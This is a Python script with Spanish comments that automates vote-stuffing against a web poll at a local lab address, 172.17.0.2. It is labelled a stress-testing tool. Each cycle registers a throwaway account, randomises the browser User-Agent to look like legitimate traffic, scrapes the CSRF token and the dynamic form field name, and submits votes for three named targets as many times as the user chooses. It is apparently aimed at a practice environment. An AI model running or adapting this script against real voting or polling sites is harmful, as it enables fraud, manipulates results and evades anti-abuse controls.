import requests
from bs4 import BeautifulSoup
import random
import string
import time
import sys

# Configuración de los endpoints identificados durante el reconocimiento
BASE_URL = "http://172.17.0.2"
SIGNUP_URL = f"{BASE_URL}/signup.php"
VOTE_URL = f"{BASE_URL}/vote.php"
TARGETS = ["PixelKing", "N3onByte", "xXShadowXx"]

def generar_cadena(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))

def realizar_ciclo_voto(objetivo):
    """Simulación de flujo de usuario: Registro e interacción con el formulario"""
    s = requests.Session()
    
    # User-Agent aleatorio para simular diversos navegadores legítimos
    s.headers.update({
        'User-Agent': f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{random.randint(110, 125)}.0.0.0 Safari/537.36',
        'Referer': VOTE_URL
    })

    # Generación de credenciales para la prueba de carga
    user = f"user_{generar_cadena(5)}"
    
    try:
        # 1. Registro de la identidad temporal
        s.post(SIGNUP_URL, data={'username': user, 'password': '1'})

        # 2. Análisis del formulario para extraer parámetros de sesión (CSRF y campos dinámicos)
        res_page = s.get(VOTE_URL)
        soup = BeautifulSoup(res_page.text, 'html.parser')
        
        # Extracción del token de seguridad identificado en el HTML
        csrf = soup.find('input', {'name': '_csrf'})['value']
        # Localización del nombre del campo de entrada (variable según la sesión)
        field_name = soup.find('input', {'type': 'radio'})['name']

        # 3. Envío de la petición estructurada
        payload = { '_csrf': csrf, field_name: objetivo }
        r = s.post(VOTE_URL, data=payload)
        
        if "Voto registrado" in r.text:
            return True
        return False

    except Exception:
        return False

if __name__ == "__main__":
    print("\n" + "="*50)
    print(" 🛠️ HERRAMIENTA DE PRUEBA DE ESTRÉS - VOTACIÓN")
    print("="*50)

    try:
        cantidad = int(input("\n[?] Cantidad de interacciones por objetivo: "))
        delay = float(input("[?] Intervalo entre peticiones (segundos): "))
    except ValueError:
        sys.exit("[!] Error: Ingrese valores numéricos.")

    pool = TARGETS * cantidad
    random.shuffle(pool) 
    
    total_tareas = len(pool)
    exitos = 0
    inicio = time.time()

    print(f"\n[*] Procesando {total_tareas} peticiones...")

    try:
        for i, target in enumerate(pool, 1):
            if realizar_ciclo_voto(target):
                exitos += 1
                status = "✔️"
            else:
                status = "❌"
            
            sys.stdout.write(f"\r[{i}/{total_tareas}] {status} Objetivo: {target:<12} | Completados: {exitos}")
            sys.stdout.flush()
            
            if delay > 0:
                time.sleep(delay)

    except KeyboardInterrupt:
        print("\n\n[!] Interrumpido.")

    duracion = time.time() - inicio
    print(f"\n\nResumen: {exitos} exitosos en {duracion:.2f}s")
